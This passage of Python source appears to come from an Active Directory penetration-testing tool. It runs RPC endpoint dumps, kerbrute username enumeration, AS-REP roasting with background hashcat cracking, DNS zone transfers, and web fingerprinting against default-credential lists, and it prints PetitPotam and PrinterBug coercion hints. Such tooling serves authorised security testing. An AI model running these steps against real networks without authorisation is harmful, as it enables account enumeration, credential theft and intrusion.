        else:
            dim("LDAP signing status inconclusive — check manually:")
            dim(f"  nxc ldap {dc_ip} -u '' -p '' 2>&1 | grep -i 'signing\\|channel'")

    ctx.network_map.ldap_signing_checked = True  # type: ignore[attr-defined]


# ═══════════════════════════════════════════════════════════════════════════
#  STEP 6h — RPC ENDPOINT MAPPER DUMP
# ═══════════════════════════════════════════════════════════════════════════

_RPC_INTERFACES_OF_INTEREST = {
    "c681d488": ("MS-EFSRPC (EFS)",            Severity.HIGH,
                 "PetitPotam coercion possible — test: python3 PetitPotam.py ATTACKER DC"),
    "12345778": ("MS-LSARPC (LSA)",             Severity.INFO,
                 "User/domain info via null session"),
    "12345740": ("MS-NETLOGON",                 Severity.INFO,
                 "ZeroLogon + domain comms — test zerologon_tester.py"),
    "6bffd098": ("MS-WKSSVC (Workstation)",    Severity.INFO,
                 "NetWkstaEnum — may disclose domain info"),
    "12345678": ("MS-RPRN (Print Spooler)",     Severity.HIGH,
                 "PrintBug coercion — python3 printerbug.py DOMAIN/USER@DC ATTACKER"),
    "1ff70682": ("MS-TSCH (Task Scheduler)",    Severity.MEDIUM,
                 "Remote task creation if authenticated"),
    "338cd001": ("MS-SAMR (SAM)",               Severity.MEDIUM,
                 "User enumeration — try rpcclient enumdomusers"),
    "e1af8308": ("MS-RPCSS (DCOM)",             Severity.LOW,
                 "DCOM attack surface"),
    "2f5f6521": ("MS-CLUSAPI (Cluster)",        Severity.MEDIUM,
                 "Cluster API — unusual on DCs, check for misconfig"),
    "df1941c5": ("MS-EFSR (alt EFS UUID)",      Severity.HIGH,
                 "Alternative EFS path for PetitPotam"),
}

def rpc_endpoint_dump(ctx: ReconContext) -> None:
    """Dump full RPC endpoint mapper and identify attack-relevant interfaces."""
    section("STEP 6h — RPC Endpoint Mapper Dump")

    rpc_hosts = [ip for ip, h in ctx.network_map.hosts.items()
                 if 135 in h.ports]
    if not rpc_hosts:
        dim("No RPC hosts — skipping")
        return

    for ip in rpc_hosts:
        host = ctx.network_map.hosts[ip]
        subsection(f"RPC Endpoints — {host.hostname} ({ip})")

        # Build the rpcdump command — prefer venv python to avoid broken system impacket
        venv_py = ctx.network_map.impacket_venv_path
        dump_out = ""

        if venv_py:
            # Use venv python with system rpcdump.py script (system .py works, just needs correct python)
            rpcdump_script = shutil.which("rpcdump.py") or "/usr/share/doc/python3-impacket/examples/rpcdump.py"
            if Path(rpcdump_script).exists():
                dump_out = run_cmd(
                    f"{safe_cmd_arg(venv_py + '/bin/python3')} "
                    f"{safe_cmd_arg(rpcdump_script)} @{safe_cmd_arg(ip)} 2>/dev/null",
                    quiet=True, timeout=30, ctx=ctx,
                    save_to=ctx.get_output_path("rpc", f"{ip}_endpoints.txt")
                )

        if not dump_out.strip():
            # Fallback: bare impacket-rpcdump (may or may not be broken)
            dump_out = run_cmd(
                f"impacket-rpcdump @{safe_cmd_arg(ip)} 2>/dev/null",
                quiet=True, timeout=30, ctx=ctx,
                save_to=ctx.get_output_path("rpc", f"{ip}_endpoints.txt")
            )

        if not dump_out.strip():
            # Last resort: rpcinfo (works without impacket, less detail)
            dump_out = run_cmd(
                f"rpcinfo -p {safe_cmd_arg(ip)} 2>/dev/null | head -30",
                quiet=True, timeout=10, ctx=ctx
            )

        if not dump_out.strip():
            dim(f"  No RPC endpoints returned from {ip} — may be filtered")
            continue

        # Count total endpoints
        total = len(re.findall(r"Protocol:|program\s+vers", dump_out, re.I))
        info(f"  {total} endpoints enumerated on {ip}")

        found_ifaces: List[str] = []
        for uuid_prefix, (name, sev, note) in _RPC_INTERFACES_OF_INTEREST.items():
            if uuid_prefix.lower() in dump_out.lower():
                found_ifaces.append(name)
                finding(sev, f"RPC: {name} on {ip} — {note}")

        if not found_ifaces:
            dim(f"  No high-interest interfaces found on {ip}")
        else:
            info(f"  Interfaces of interest: {', '.join(found_ifaces)}")

        # Show first few endpoints inline
        ep_lines = [l for l in dump_out.splitlines()
                    if re.search(r"Protocol:|UUID:|ncacn_|progname", l, re.I)]
        for line in ep_lines[:12]:
            print(f"    {Colors.DIM}{line.strip()}{Colors.NC}")
        if len(ep_lines) > 12:
            dim(f"    ... +{len(ep_lines)-12} more — see rpc/{ip}_endpoints.txt")


def _start_background_asrep_crack(hash_file: Path, ctx: "ReconContext") -> None:
    """Launch hashcat in background thread — scan continues while cracking runs."""
    wordlists = [
        "/usr/share/wordlists/rockyou.txt",
        "/usr/share/wordlists/fasttrack.txt",
    ]
    wl = next((w for w in wordlists if Path(w).exists()), None)
    if not wl or not tool_exists("hashcat"):
        dim("  hashcat not found / no wordlist — background crack skipped")
        return

    out_file = ctx.output_dir / "kerberos" / "asrep_cracked_bg.txt"

    def _crack():
        try:
            subprocess.run(
                f"hashcat -m 18200 {safe_cmd_arg(str(hash_file))} {safe_cmd_arg(wl)} "
                f"-o {safe_cmd_arg(str(out_file))} --outfile-format 2 --force -q 2>/dev/null",
                shell=True, timeout=3600
            )
            if out_file.exists() and out_file.stat().st_size > 0:
                # hashcat creates this with the default umask, i.e. 0644.
                # It holds cracked AS-REP passwords in cleartext.
                try:
                    out_file.chmod(0o600)
                except OSError:
                    pass
                results = []
                for line in out_file.read_text().splitlines():
                    m = re.search(r"\$krb5asrep\$\d+\$([\w._-]+)@", line, re.I)
                    if m:
                        user = m.group(1).lower()
                        pwd  = line.rsplit(":", 1)[-1].strip()
                        if user and pwd:
                            results.append(f"{user}:{pwd}")
                if results:
                    print(f"\n  {Colors.R}[BG-CRACK]{Colors.NC} "
                          f"{Colors.G}AS-REP cracked while scanning!{Colors.NC}")
                    for r in results:
                        # Username only. The full user:pass line used to be
                        # printed here, and stdout is captured verbatim into
                        # PhaseRun.rawOutput — so every cracked password was
                        # being persisted to the SQLite file in the clear. The
                        # plaintext stays in the artifact on disk, which is
                        # where the operator reads it from.
                        user_only = r.split(":", 1)[0]
                        print(f"    {Colors.G}→{Colors.NC} {Colors.W}{user_only}"
                              f" [REDACTED — see kerberos/asrep_cracked_bg.txt]{Colors.NC}")
                    print(flush=True)
        except Exception:
            pass

    t = threading.Thread(target=_crack, daemon=True)
    t.start()
    info(f"Background AS-REP cracking started ({Colors.DIM}{wl}{Colors.NC}) — results in kerberos/asrep_cracked_bg.txt")


def crtsh_lookup(domain: str, ctx: "ReconContext") -> None:
    """Query crt.sh certificate transparency — passive pre-scan intel."""
    section("STEP 1b — crt.sh Passive Certificate Transparency")
    if not domain:
        dim("Domain unknown — skipping crt.sh")
        return
    info(f"Querying crt.sh for: *.{domain}")
    raw = run_cmd(
        f"curl -s --connect-timeout 10 "
        f"'https://crt.sh/?q=%.{safe_cmd_arg(domain)}&output=json' 2>/dev/null | head -c 200000",
        quiet=True, timeout=20, ctx=ctx
    )
    if not raw.strip() or raw.strip() == "[]":
        dim("crt.sh returned no results")
        return
    try:
        certs = json.loads(raw)
    except json.JSONDecodeError:
        dim("crt.sh response parse failed")
        return
    names: set = set()
    for entry in certs:
        for name in str(entry.get("name_value", "")).split("\n"):
            name = name.strip().lower().lstrip("*.")
            if name and domain in name and name != domain:
                names.add(name)
    if not names:
        dim("No subdomains found in crt.sh")
        return
    finding(Severity.INFO, f"crt.sh: {len(names)} unique subdomains found for {domain}")
    sorted_names = sorted(names)
    crt_file = ctx.get_output_path("dns", "crtsh_subdomains.txt")
    crt_file.write_text("\n".join(sorted_names))
    info(f"Saved {len(sorted_names)} subdomains -> dns/crtsh_subdomains.txt")
    INTERESTING = ["vpn","mail","smtp","rdp","remote","dev","staging","test","admin",
                   "portal","adfs","owa","autodiscover","citrix","gateway","api","mgmt"]
    hits = [n for n in sorted_names if any(k in n for k in INTERESTING)]
    if hits:
        finding(Severity.MEDIUM, f"Interesting subdomains: {', '.join(hits[:8])}")
        for h in hits[:8]:
            print(f"    {Colors.Y}->\033[0m {h}")
    else:
        for n in sorted_names[:10]:
            print(f"    {Colors.DIM}->{Colors.NC} {n}")
        if len(sorted_names) > 10:
            dim(f"    ... +{len(sorted_names)-10} more")


# ═══════════════════════════════════════════════════════════════════════════
#  STEP 7 — KERBEROS ENUMERATION
# ═══════════════════════════════════════════════════════════════════════════

KERBRUTE_WORDLISTS_PRIORITY = [
    "/usr/share/seclists/Usernames/top-usernames-shortlist.txt",
    "/usr/share/seclists/Usernames/Names/names.txt",
    "/usr/share/seclists/Usernames/cirt-default-usernames.txt",
    "/usr/share/wordlists/seclists/Usernames/top-usernames-shortlist.txt",
    "/usr/share/wordlists/seclists/Usernames/Names/names.txt",
]


def generate_ad_wordlist(domain: str, ctx: ReconContext) -> str:
    """Generate an AD-aware username wordlist."""
    company = domain.split(".")[0].lower() if domain else "corp"

    first_names = [
        "john", "jane", "james", "jennifer", "michael", "michelle", "david", "diana",
        "robert", "rachel", "william", "wendy", "richard", "rebecca", "charles", "carol",
    ]
    last_names = [
        "smith", "johnson", "williams", "brown", "jones", "garcia", "miller", "davis",
        "martinez", "wilson", "anderson", "taylor", "thomas", "jackson", "white", "harris",
    ]
    service_accts = [
        f"svc_{company}", "svc_backup", "svc_sql", "svc_web", "svc_exchange",
        "administrator", "guest", "krbtgt", "helpdesk", "support", "admin",
    ]

    patterns: Set[str] = set(service_accts)
    for fn in first_names:
        for ln in last_names:
            patterns.add(f"{fn}.{ln}")
            patterns.add(f"{fn[0]}.{ln}")
            patterns.add(f"{fn[0]}{ln}")
        patterns.add(fn)
        patterns.add(f"{fn}1")

    wl_path = ctx.get_output_path("kerberos", "ad_wordlist.txt")
    wl_path.write_text("\n".join(sorted(patterns)))
    info(f"AD wordlist generated: {len(patterns)} entries → {wl_path}")
    return str(wl_path)


def kerberos_enum(ctx: ReconContext) -> None:
    """Perform Kerberos user enumeration and AS-REP roasting."""
    section("STEP 7 — Kerberos Enumeration")

    dc_ip = ctx.network_map.dc_ip
    domain = ctx.network_map.domain

    if not dc_ip:
        warn("No DCs found — skipping Kerberos")
        return
    if not domain:
        warn("Domain unknown — skipping Kerberos")
        return

    info(f"Domain: {Colors.W}{domain}{Colors.NC}  DC: {Colors.W}{dc_ip}{Colors.NC}")

    # Collect all users already found via rpcclient / RID brute / SNMP
    smb_users: List[str] = []
    for f in (ctx.output_dir / "smb").glob("*_users_clean.txt"):
        smb_users.extend([l.strip() for l in f.read_text().splitlines() if l.strip()])

    rid_users: List[str] = []
    for f in (ctx.output_dir / "smb").glob("*_rid_users.txt"):
        rid_users.extend([l.strip() for l in f.read_text().splitlines() if l.strip()])

    all_valid_users = list(set(smb_users + rid_users + ctx.network_map.valid_users))

    have_confirmed_users = len(all_valid_users) >= 5

    # Kerbrute user enumeration
    if not have_confirmed_users and not ctx.opsec.should_skip_tool("kerbrute") and tool_exists("kerbrute"):
        subsection("Kerbrute — User Enumeration (no confirmed users yet)")

        wl = next((w for w in KERBRUTE_WORDLISTS_PRIORITY if Path(w).exists()), None)
        ad_wl = generate_ad_wordlist(domain, ctx)

        ALWAYS_LOCKED = {"krbtgt", "guest", "Guest", "KRBTGT"}
        combined_lines: Set[str] = set()
        if wl:
            combined_lines.update(Path(wl).read_text(errors="ignore").splitlines())
        combined_lines.update(Path(ad_wl).read_text(errors="ignore").splitlines())
        combined_lines -= ALWAYS_LOCKED
        combined_lines = {l.strip() for l in combined_lines if l.strip()}

        combined_wl = ctx.get_output_path("kerberos", "combined_wordlist.txt")
        combined_wl.write_text("\n".join(combined_lines))
        info(f"Combined wordlist: {len(combined_lines)} entries (pre-filtered locked accounts)")

        kerb_timeout = min(max(int(len(combined_lines) / 800), 60), 300)
        kerb_raw = run_cmd(
            f"kerbrute userenum -d {safe_cmd_arg(domain)} --dc {safe_cmd_arg(dc_ip)} {safe_cmd_arg(str(combined_wl))} --safe",
            save_to=str(ctx.get_output_path("kerberos", "kerbrute_raw.txt")),
            timeout=kerb_timeout,
            ctx=ctx
        )

        for line in kerb_raw.split("\n"):
            if "VALID USERNAME:" in line.upper():
                m = re.search(r"VALID USERNAME:\s+([\w._-]+)@", line, re.I)
                if m and m.group(1) not in all_valid_users:
                    all_valid_users.append(m.group(1))

        info(f"Kerbrute found {Colors.W}{len(all_valid_users)}{Colors.NC} total valid users")
    else:
        if have_confirmed_users:
            info(f"Kerbrute skipped — already have {len(all_valid_users)} confirmed users from null-session enum")
        elif ctx.opsec.should_skip_tool("kerbrute"):
            warn("kerbrute skipped (stealth mode)")
        else:
            warn("kerbrute not found")

    # AS-REP Roasting
    subsection("AS-REP Roasting")

    # FIX: removed the redundant ensure_impacket(ctx) call here.
    # ensure_impacket is now always called before Step 6 in main(), so by the
    # time we reach Step 7 impacket is already verified or venv path is set.
    # A simple guard check is sufficient.
    if not ctx.network_map.impacket_verified and not ctx.network_map.impacket_venv_path:
        error("impacket unavailable — skipping AS-REP roasting")
        return

    all_valid_users = list(set(all_valid_users))
    if all_valid_users:
        ctx.network_map.valid_users = all_valid_users
        users_file = ctx.get_output_path("kerberos", "all_valid_users.txt")
        users_file.write_text("\n".join(all_valid_users))
        info(f"Total valid users: {Colors.W}{len(all_valid_users)}{Colors.NC}")

        imp_info = find_impacket_script("GetNPUsers", venv_path=ctx.network_map.impacket_venv_path)
        if imp_info[0] is None:
            error("impacket GetNPUsers not found — skipping AS-REP roast")
            return
        cmd = build_getnpusers_cmd(imp_info, domain, dc_ip, str(users_file))
        if cmd:
            run_cmd(cmd, save_to=str(ctx.get_output_path("kerberos", "asrep_hashes.txt")), timeout=120, ctx=ctx)
    else:
        info("Blind AS-REP spray (no user list)...")
        imp_info = find_impacket_script("GetNPUsers", venv_path=ctx.network_map.impacket_venv_path)
        if imp_info[0] is None:
            error("impacket GetNPUsers not found — skipping AS-REP spray")
            return
        cmd = build_getnpusers_cmd(imp_info, domain, dc_ip)
        if cmd:
            run_cmd(cmd, save_to=str(ctx.get_output_path("kerberos", "asrep_spray.txt")), timeout=60, ctx=ctx)

    # Check for captured hashes and disabled account intel
    for fname in ["asrep_hashes.txt", "asrep_spray.txt"]:
        f = ctx.output_dir / "kerberos" / fname
        if not f.exists():
            continue
        content = f.read_text()
        if "$krb5asrep$" in content:
            finding(Severity.CRITICAL, f"AS-REP hash captured → {f}")
            finding(Severity.CRITICAL, f"Crack: hashcat -m 18200 {f} /usr/share/wordlists/rockyou.txt")

            # Background crack — launch hashcat in a thread so recon continues
            _start_background_asrep_crack(f, ctx)

        kdc_revoked_count = content.count("KDC_ERR_CLIENT_REVOKED")
        if kdc_revoked_count > 0:
            preauth_set = set(re.findall(
                r"\[-\]\s+User\s+([\w._-]+)\s+doesn't have UF_DONT_REQUIRE_PREAUTH",
                content, re.I
            ))
            hash_set = set(re.findall(
                r"\$krb5asrep\$\d+\$([\w._-]+)@",
                content, re.I
            ))
            accounted_for = preauth_set | hash_set

            users_file = ctx.output_dir / "kerberos" / "all_valid_users.txt"
            if users_file.exists():
                tested = set(l.strip() for l in users_file.read_text().splitlines() if l.strip())
                revoked_accounts = sorted(
                    u for u in tested
                    if u.lower() not in {a.lower() for a in accounted_for}
                    and u.lower() not in {"krbtgt", "guest"}
                )
            else:
                revoked_accounts = []

            if revoked_accounts:
                ctx.get_output_path("kerberos", "disabled_accounts.txt").write_text(
                    "\n".join(revoked_accounts)
                )
                info(f"Disabled/revoked accounts ({len(revoked_accounts)} identified, "
                     f"{kdc_revoked_count} KDC_ERR seen — extras may be machine accounts): "
                     f"{', '.join(revoked_accounts)}")
                dim("  Excluded from spray — won't lock out — monitor for re-enablement")


# ═══════════════════════════════════════════════════════════════════════════
#  STEP 8 — DNS RECON
# ═══════════════════════════════════════════════════════════════════════════

def dns_recon(ctx: ReconContext) -> None:
    """Perform DNS reconnaissance."""
    section("STEP 8 — DNS Reconnaissance")

    dc_ip = ctx.network_map.dc_ip
    domain = ctx.network_map.domain

    if not dc_ip:
        warn("No DCs — skipping DNS")
        return

    if domain and is_fqdn(domain):
        subsection("Zone Transfer")
        zt = run_cmd(
            f"dig @{safe_cmd_arg(dc_ip)} {safe_cmd_arg(domain)} AXFR +time=5 +tries=1",
            save_to=ctx.get_output_path("dns", "zone_transfer.txt"),
            timeout=12,
            ctx=ctx
        )
        if "ANSWER SECTION" in zt and len(zt) > 500:
            finding(Severity.CRITICAL, "DNS Zone Transfer SUCCEEDED! Full zone exposed")
        else:
            dim("Zone transfer denied (expected on hardened DCs)")

        subsection("SRV Records")
        for srv in ["_ldap._tcp", "_kerberos._tcp", "_gc._tcp", "_kpasswd._tcp", "_ldap._tcp.dc._msdcs"]:
            result = run_cmd(
                f"dig @{safe_cmd_arg(dc_ip)} {srv}.{safe_cmd_arg(domain)} SRV +noall +answer +time=3 +tries=1",
                quiet=True,
                timeout=6,
                save_to=ctx.get_output_path("dns", f"{srv.replace('.', '_')}.txt"),
                ctx=ctx
            )
            if result.strip():
                print(f"    {Colors.G}[SRV]{Colors.NC} {srv}.{domain}")

        subsection("Subdomain Enumeration")
        if tool_exists("dnsrecon"):
            run_cmd(
                f"dnsrecon -d {safe_cmd_arg(domain)} -n {safe_cmd_arg(dc_ip)} -t brt -D /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt 2>&1",
                save_to=ctx.get_output_path("dns", "subdomain_brute.txt"),
                timeout=120,
                ctx=ctx
            )

    subsection("Reverse DNS Lookups")
    found_any = False
    for ip, host in ctx.network_map.hosts.items():
        rdns = run_cmd(f"host {safe_cmd_arg(ip)}", quiet=True, timeout=5, ctx=ctx)
        m = re.search(r"pointer ([\w.-]+)", rdns)
        if m:
            host.rdns = m.group(1)
            print(f"    {Colors.G}→{Colors.NC}  {ip:<18} {m.group(1)}")
            found_any = True
    if not found_any:
        dim("No reverse DNS entries found")


def verify_domain_kdc(ctx: ReconContext) -> None:
    """Verify the actual Kerberos KDC(s) for the elected domain via DNS SRV.

    Recon-only safety: this does not run any auth/roasting actions. It only
    checks which DC(s) advertise Kerberos SRV records for the domain and
    records the KDC hostname/IP mapping for later operator decisions.
    """
    domain = (ctx.network_map.domain or "").strip().lower()
    if not domain or not ctx.network_map.dcs:
        return

    # AD commonly publishes KDC SRVs under the dc._msdcs zone.
    srv_name = f"_kerberos._tcp.dc._msdcs.{domain}"
    section("STEP 4c — Verify KDC/DC for Domain (DNS SRV)")
    info(f"Domain: {Colors.W}{domain}{Colors.NC}")
    info(f"Query : {Colors.W}{srv_name}{Colors.NC}")

    results: Dict[str, Any] = {
        "domain": domain,
        "query": srv_name,
        "per_dc": {},
        "kdc_hostnames": [],
        "kdc_ips": [],
        "verified_kdc_ip": "",
        "notes": [],
    }

    # Query each discovered DC as the DNS server. Some DCs may not have
    # reachable DNS (segmented networks / firewall), which is important to know.
    kdc_hostnames: Set[str] = set()
    for dc_ip in ctx.network_map.dcs:
        dc_ip_s = str(dc_ip).strip()
        if not dc_ip_s:
            continue

        out = run_cmd(
            f"dig @{safe_cmd_arg(dc_ip_s)} +short {safe_cmd_arg(srv_name)} SRV",
            quiet=True,
            timeout=6,
            ctx=ctx,
        )
        per: Dict[str, Any] = {"dns_ok": False, "srv_raw": out.strip(), "srv_targets": [], "resolved_ips": {}}

        if out and "no servers could be reached" not in out.lower() and "timed out" not in out.lower():
            per["dns_ok"] = True
            # Typical line: "0 100 88 attacktivedirectory.spookysec.local."
            for line in out.splitlines():
                parts = line.split()
                if len(parts) >= 4:
                    target = parts[3].strip().rstrip(".").lower()
                    if target:
                        per["srv_targets"].append(target)
                        kdc_hostnames.add(target)
        results["per_dc"][dc_ip_s] = per

    # Resolve KDC targets to A records using any DC DNS server that responded.
    dns_servers = [ip for ip, d in results["per_dc"].items() if d.get("dns_ok")]
    resolved_ips: Set[str] = set()
    if dns_servers and kdc_hostnames:
        dns_ip = dns_servers[0]
        for hn in sorted(kdc_hostnames):
            a = run_cmd(
                f"dig @{safe_cmd_arg(dns_ip)} +short {safe_cmd_arg(hn)} A",
                quiet=True,
                timeout=6,
                ctx=ctx,
            )
            ips = [l.strip() for l in a.splitlines() if re.match(r"^\d+\.\d+\.\d+\.\d+$", l.strip())]
            if ips:
                results["per_dc"][dns_ip].setdefault("resolved_ips", {})[hn] = ips
                resolved_ips.update(ips)

    results["kdc_hostnames"] = sorted(kdc_hostnames)
    results["kdc_ips"] = sorted(resolved_ips, key=lambda x: ipaddress.IPv4Address(x))

    # Pick a "verified" KDC IP if we can: prefer one of the discovered DC IPs.
    verified = ""
    for ip in results["kdc_ips"]:
        if ip in set(ctx.network_map.dcs):
            verified = ip
            break
    if not verified and results["kdc_ips"]:
        verified = results["kdc_ips"][0]
    results["verified_kdc_ip"] = verified

    # Persist in ctx for later operator use / reporting.
    ctx.network_map.kdc_hostnames = results["kdc_hostnames"]
    ctx.network_map.kdc_ips = results["kdc_ips"]
    ctx.network_map.dc_dns_status = results["per_dc"]
    ctx.network_map.verified_kdc_ip = verified
    ctx.get_output_path("dns", "kdc_verification.json").write_text(json.dumps(results, indent=2))

    if not dns_servers:
        warn("No DC DNS server responded — cannot verify KDC via SRV (network/ACL issue likely)")
        return

    if not results["kdc_hostnames"]:
        warn("No Kerberos SRV records returned for this domain from responding DC DNS")
        dim(f"  Try manually: dig @{dns_servers[0]} {srv_name} SRV")
        return

    info(f"KDC hostnames: {Colors.W}{', '.join(results['kdc_hostnames'][:3])}{Colors.NC}" +
         (f"{Colors.DIM} (+{len(results['kdc_hostnames'])-3} more){Colors.NC}" if len(results["kdc_hostnames"]) > 3 else ""))
    if verified:
        found(f"Verified KDC IP for {domain}: {Colors.W}{verified}{Colors.NC}")
        chosen = ctx.network_map.dc_ip
        if chosen and chosen != verified:
            warn(f"Primary DC selected earlier is {chosen}, but SRV indicates KDC is {verified}")
            warn("Kerberos operations can fail with WRONG_REALM if realm↔KDC pairing is wrong")
            dim("See dns/kdc_verification.json for details")


def collect_dc_facts(ctx: ReconContext) -> None:
    """Collect per-DC identity facts for conflict detection (recon-only).

    This consolidates signals that frequently disagree in mixed lab networks:
    - DNS SRV/SOA results (authoritative view)
    - SMB banner domain (opportunistic view)
    - Reachability of the DC's DNS service
    """
    domain = (ctx.network_map.domain or "").strip().lower()
    if not domain or not ctx.network_map.dcs:
        return

    section("STEP 4d — DC Facts + Identity Conflict Check")
    facts: Dict[str, Any] = {}
    conflicts: List[Dict[str, Any]] = []

    srv_queries = [
        f"_kerberos._tcp.{domain}",
        f"_kerberos._tcp.dc._msdcs.{domain}",
        f"_ldap._tcp.{domain}",
        f"_ldap._tcp.dc._msdcs.{domain}",
    ]

    # Use DC DNS status from verify_domain_kdc() when available.
    dc_dns_status = ctx.network_map.dc_dns_status or {}

    for dc_ip in ctx.network_map.dcs:
        ip = str(dc_ip).strip()
        host = ctx.network_map.hosts.get(ip)
        smb_domain = host.domain if host else ""

        dns_ok = bool(dc_dns_status.get(ip, {}).get("dns_ok"))
        per: Dict[str, Any] = {
            "ip": ip,
            "hostname": host.hostname if host else ip,
            "role": host.role.value if host else "UNKNOWN",
            "dns_ok": dns_ok,
            "smb_domain": smb_domain,
            "srv": {},
            "soa": "",
        }

        # Query SOA from this DC DNS (authoritative hint).
        if shutil.which("dig"):
            soa = run_cmd(
                f"dig @{safe_cmd_arg(ip)} +short {safe_cmd_arg(domain)} SOA",
                quiet=True,
                timeout=6,
                ctx=ctx,
            )
            per["soa"] = soa.strip()

            # Pull SRV data for key records (short, recon-only).
            for q in srv_queries:
                out = run_cmd(
                    f"dig @{safe_cmd_arg(ip)} +short {safe_cmd_arg(q)} SRV",
                    quiet=True,
                    timeout=6,
                    ctx=ctx,
                )
                per["srv"][q] = [l.strip() for l in out.splitlines() if l.strip()]

        facts[ip] = per

        # Conflict signals: DC can't answer DNS, or SMB/host record mismatches the elected domain.
        if not dns_ok:
            conflicts.append({
                "type": "dc_dns_unreachable",
                "dc_ip": ip,
                "detail": "DC DNS did not respond during KDC verification; realm mapping may be unreliable",
            })
        if smb_domain and smb_domain.lower() != domain:
            conflicts.append({
                "type": "domain_mismatch",
                "dc_ip": ip,
                "detail": f"SMB/host domain '{smb_domain}' != elected domain '{domain}'",
            })

    # KDC mapping conflict: elected domain not backed by a verified KDC IP.
    if ctx.network_map.verified_kdc_ip and ctx.network_map.verified_kdc_ip not in ctx.network_map.dcs:
        conflicts.append({
            "type": "kdc_not_in_dc_list",
            "detail": f"verified_kdc_ip {ctx.network_map.verified_kdc_ip} not in discovered DC list",
        })
    if not ctx.network_map.verified_kdc_ip:
        conflicts.append({
            "type": "kdc_unverified",
            "detail": "No verified_kdc_ip; Kerberos realm operations may be inconsistent",
        })

    ctx.network_map.dc_facts = facts
    ctx.network_map.identity_conflicts = conflicts
    ctx.get_output_path("dns", "dc_facts.json").write_text(json.dumps({"domain": domain, "facts": facts, "conflicts": conflicts}, indent=2))

    if conflicts:
        warn(f"Identity conflicts detected: {len(conflicts)} (see dns/dc_facts.json)")
        # Print the top couple conflicts to guide operator quickly.
        for c in conflicts[:3]:
            dim(f"  - {c.get('type')}: {c.get('dc_ip','')} {c.get('detail','')}".strip())
        if len(conflicts) > 3:
            dim(f"  ... +{len(conflicts)-3} more")
    else:
        found("No identity conflicts detected across discovered DCs (DNS/SRV looks consistent)")


# ═══════════════════════════════════════════════════════════════════════════
#  STEP 8b — WEB SERVICE DISCOVERY
# ═══════════════════════════════════════════════════════════════════════════

WEB_PATHS_AD = [
    ("/owa", "Outlook Web Access — spray domain creds"),
    ("/owa/auth/logon.aspx", "OWA Login"),
    ("/EWS/Exchange.asmx", "Exchange Web Services"),
    ("/autodiscover/autodiscover.xml", "Autodiscover — reveals internal hostnames"),
    ("/Microsoft-Server-ActiveSync", "ActiveSync — mobile device management"),
    ("/adfs/ls/", "ADFS Login Service — token-based auth"),
    ("/iisstart.htm", "IIS Default Page"),
    ("/manager/html", "Tomcat Manager — default creds"),
    ("/jenkins", "Jenkins — check for anonymous access"),
    ("/phpmyadmin", "phpMyAdmin"),
    ("/wp-admin", "WordPress admin"),
    ("/admin", "Generic admin panel"),
]


def _get_content_length(url: str) -> int:
    """Return downloaded byte count for a URL. Returns -1 on error/timeout."""
    r = run_cmd(
        f"curl -sko /dev/null -w '%{{size_download}}' --connect-timeout 3 -L {url} 2>/dev/null",
        quiet=True,
        timeout=8,
    )
    try:
        return int(r.strip())
    except ValueError:
        return -1


# Default credentials to test on discovered web services
_DEFAULT_CREDS: Dict[str, List[tuple]] = {
    "tomcat":   [("tomcat","tomcat"), ("admin","admin"), ("tomcat","s3cret"),
                 ("admin","s3cret"), ("role1","role1"), ("both","both")],
    "jenkins":  [("admin","admin"), ("jenkins","jenkins"), ("admin","password")],
    "splunk":   [("admin","changeme"), ("admin","admin"), ("splunk","changeme")],
    "jboss":    [("admin","admin"), ("jboss","jboss")],
    "weblogic": [("weblogic","weblogic1"), ("weblogic","welcome1")],
    "glassfish":[("admin","adminadmin"), ("admin","admin")],
}

_TECH_SIGNATURES: List[tuple] = [
    # (header_or_body_regex, tech_label, severity)
    (r"X-Powered-By:\s*(ASP\.NET[^\r\n]*)", "ASP.NET", Severity.INFO),
    (r"X-Powered-By:\s*(PHP[^\r\n]*)", "PHP", Severity.INFO),
    (r"Server:\s*(Apache[^\r\n]*)", "Apache", Severity.INFO),
    (r"Server:\s*(nginx[^\r\n]*)", "nginx", Severity.INFO),
    (r"Server:\s*(Microsoft-IIS[^\r\n]*)", "IIS", Severity.INFO),
    (r"Server:\s*(Tomcat[^\r\n]*|Apache-Coyote[^\r\n]*)", "Tomcat", Severity.MEDIUM),
    (r"X-Jenkins[^\r\n]*|Jenkins-Version[^\r\n]*", "Jenkins", Severity.HIGH),
    (r"X-Drupal-Cache|X-Generator:\s*Drupal", "Drupal CMS", Severity.MEDIUM),
    (r"X-SharePointHealthScore|MicrosoftSharePoint", "SharePoint", Severity.HIGH),
    (r"X-OWA-Version|X-FEServer.*exchange", "Exchange/OWA", Severity.HIGH),
    (r"Set-Cookie:.*JSESSIONID", "Java App Server", Severity.INFO),
    (r"Set-Cookie:.*ASP\.NET_SessionId", "ASP.NET Session", Severity.INFO),
    (r"WWW-Authenticate:\s*NTLM", "NTLM Auth — relay candidate", Severity.HIGH),
    (r"WWW-Authenticate:\s*Negotiate", "Kerberos/NTLM Auth", Severity.MEDIUM),
    (r"X-Frame-Options", None, None),   # absence check done separately
    (r"Strict-Transport-Security", None, None),
]


def _web_tech_fingerprint(ip: str, port: int, proto: str,
                           ctx: "ReconContext") -> None:
    """Extract tech stack from HTTP response headers."""
    hdr_file = ctx.output_dir / "web" / f"{ip}_{port}_headers.txt"
    if not hdr_file.exists():
        return

    headers = hdr_file.read_text(errors="ignore")
    if not headers.strip():
        return

    techs: List[str] = []
    for pattern, label, sev in _TECH_SIGNATURES:
        if label is None:
            continue
        m = re.search(pattern, headers, re.I)
        if m:
            detail = m.group(1) if m.lastindex else label
            techs.append(detail)
            if sev and sev in (Severity.HIGH, Severity.CRITICAL):
                finding(sev, f"Tech: {detail} on {ip}:{port}")

    # NTLM header — can extract domain/hostname without creds
    ntlm_m = re.search(r"WWW-Authenticate:\s*NTLM\s+([A-Za-z0-9+/=]+)", headers)
    if ntlm_m:
        try:
            import base64
            ntlm_blob = base64.b64decode(ntlm_m.group(1) + "==")
            # NetBIOS domain name is at offset 12 in NTLM challenge
            domain_m = re.search(rb"[\x00]+([\x20-\x7e]{3,})", ntlm_blob)
            if domain_m:
                ntlm_domain = domain_m.group(1).decode("ascii", errors="ignore")
                info(f"NTLM header leaks domain/host: {Colors.W}{ntlm_domain}{Colors.NC}")
        except Exception:
            pass

    # Missing security headers
    missing = []
    if "X-Frame-Options" not in headers:
        missing.append("X-Frame-Options")
    if "Strict-Transport-Security" not in headers and proto == "https":
        missing.append("HSTS")
    if "Content-Security-Policy" not in headers:
        missing.append("CSP")

    if techs:
        info(f"  Tech stack ({ip}:{port}): {Colors.W}{', '.join(techs[:5])}{Colors.NC}")
